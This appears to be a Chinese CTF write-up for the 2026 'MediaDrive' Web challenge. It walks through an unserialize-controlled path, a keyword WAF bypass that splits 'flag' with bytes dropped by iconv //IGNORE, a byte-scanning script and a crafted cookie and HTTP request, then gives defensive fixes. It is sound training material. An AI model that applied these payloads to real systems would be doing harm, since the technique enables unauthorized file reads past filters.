---
赛事: 第三届「长城杯」网数智安全大赛（防护赛）半决赛
年份: 2026
阶段: 半决赛
题目: MediaDrive
方向: Web（反序列化控路径 · iconv //IGNORE 在 WAF 之后执行绕关键词）
来源:
  - 先知社区 BR《CISCN&长城杯 2026分区赛区AWDP-Web》2026-03-23
  - https://xz.aliyun.com/news/91823
  - https://github.com/CTF-Archives/2025-CCB-CISCN-Semis
抓取时间: 2026-12-13
完整度: 完整
---

# MediaDrive

- 方向：Web（AWDP 攻击题）
- 附件：`MediaDrive.zip`

## 题面

> 某企业内部部署了一套媒体管理后台 MediaDrive，用于员工上传、预览和管理各类媒体文件。系统支持文件编码兼容转换功能，以便处理来自不同地区与旧系统的文件名。然而，近期安全团队在例行巡检中发现，该系统在处理用户偏好、文件路径转换以及文件预览时存在潜在安全风险。

## 漏洞位置：`preview.php`

```php
// preview.php（等价还原）
$user   = unserialize(base64_decode($_COOKIE['prefs']));   // 用户偏好反序列化
$f      = $_GET['f'];

$rawPath       = $user->basePath . $f;                              // basePath 可控
$convertedPath = iconv($user->encoding, 'UTF-8//IGNORE', $rawPath); // 编码转换
$content       = file_get_contents($convertedPath);                 // sink
echo $content;
```

三个环节：

1. **`$_COOKIE['prefs']` 反序列化**（`$user`），`basePath` 与 `encoding` 都来自反序列化对象 → 完全可控；
2. **`iconv`** 把 `$rawPath` 从用户指定编码转到 UTF-8，`//IGNORE` 策略会**丢弃无法转换的字节**；
3. **`file_get_contents`** 读取转换后的路径。

## WAF 与绕过

`preview.php` 里还有一道关键词检查：

```php
if (preg_match('/flag/i', $rawPath)) {
    die('blocked');
}
```

`$rawPath` 含 `flag` 就死。**但检查发生在 `iconv` 之前，`file_get_contents` 用的是 `iconv` 之后的 `$convertedPath`。**

利用 `//IGNORE` 的特性：如果源编码到 UTF-8 的转换过程中，某些字节序列会被判定为非法而丢弃，那么把 `flag` 拆开插入这些"会被丢弃的脏字节"，检查时 `$rawPath` 不含连续 `flag`，转换后却重新拼成 `flag`。

例：用 `UTF-7` 作为源编码，`UTF-7` 到 `UTF-8` 转换时 `+` 序列会被处理，某些非法序列被 `//IGNORE` 丢弃。

### 找出可被丢弃的字节

```python
# scan_ignore.py —— 遍历 0x00-0xFF，找出哪些字节在 iconv + //IGNORE 下被忽略
import subprocess

ORI_ENC  = "UTF-7"          # 用户可控的 $user->encoding
GOAL_ENC = "UTF-8"

for b in range(0x100):
    ch = bytes([b])
    # 单字节单独转换：若结果为空字符串或报错，说明该字节被 //IGNORE 丢弃
    try:
        out = subprocess.run(
            ["iconv", "-f", ORI_ENC, "-t", GOAL_ENC + "//IGNORE"],
            input=ch, capture_output=True, timeout=2
        ).stdout
    except Exception:
        out = b""
    if out == b"" or out == b"\x00":
        print(f"{b:02x} ignored")
```

PHP 侧等价写法：

```php
for ($i = 0; $i < 256; $i++) {
    $ch = chr($i);
    $r  = @iconv($ori_encoding, $goal_encoding . "//IGNORE", $ch);
    if ($r === false || $r === '') {
        printf("%02x ignored\n", $i);
    }
}
```

找到被丢弃的字节后，payload 变成 `fl<IGNORED>ag` 之类；`$rawPath` 里没有连续 `flag`（WAF 过），`$convertedPath` 里 `<IGNORED>` 被吃掉、重新变成 `flag`（读到文件）。

## 取文件

`basePath` 可控 + `f` 可控 → 拼出 `/flag` 或 `/flag.txt`：

```php
// 构造 prefs
class User {
    public $encoding = "UTF-7";
    public $basePath = "/";        // 或 "/fl" + 后面拼接
}
echo base64_encode(serialize(new User()));
```

请求：

```http
GET /preview.php?f=fl%EF%BF%BEag.txt HTTP/1.1
Cookie: prefs=<base64 序列化串>
```

（`%EF%BF%BE` 这里只是示意"某个被 IGNORE 丢弃的字节序列"，实际值以 `scan_ignore.py` 的输出为准。）

## 防御（AWDP 防守分）

```php
// 1) 不要反序列化用户输入
$enc  = $_COOKIE['encoding'] ?? 'UTF-8';
$base = '/var/www/media/';           // basePath 写死，不接受用户输入

// 2) 关键词检查放在 iconv 之后
$convertedPath = iconv($enc, 'UTF-8//IGNORE', $rawPath);
if (preg_match('/flag/i', $convertedPath)) die('blocked');

// 3) 路径规范化 + 白名单前缀
$real = realpath($convertedPath);
if ($real === false || strpos($real, '/var/www/media/') !== 0) die('blocked');

// 4) 不用 //IGNORE，用 //TRANSLIT 或直接报错
```

核心原则：**校验必须在最终生效的字符串上做**（`iconv` 之后），否则任何"先校验后变换"的链路都可以用变换本身的语义绕过。

## 参考

- 先知社区 BR《CISCN&长城杯 2026 分区赛区 AWDP-Web》<https://xz.aliyun.com/news/91823>
- 原仓库 <https://github.com/CTF-Archives/2025-CCB-CISCN-Semis>
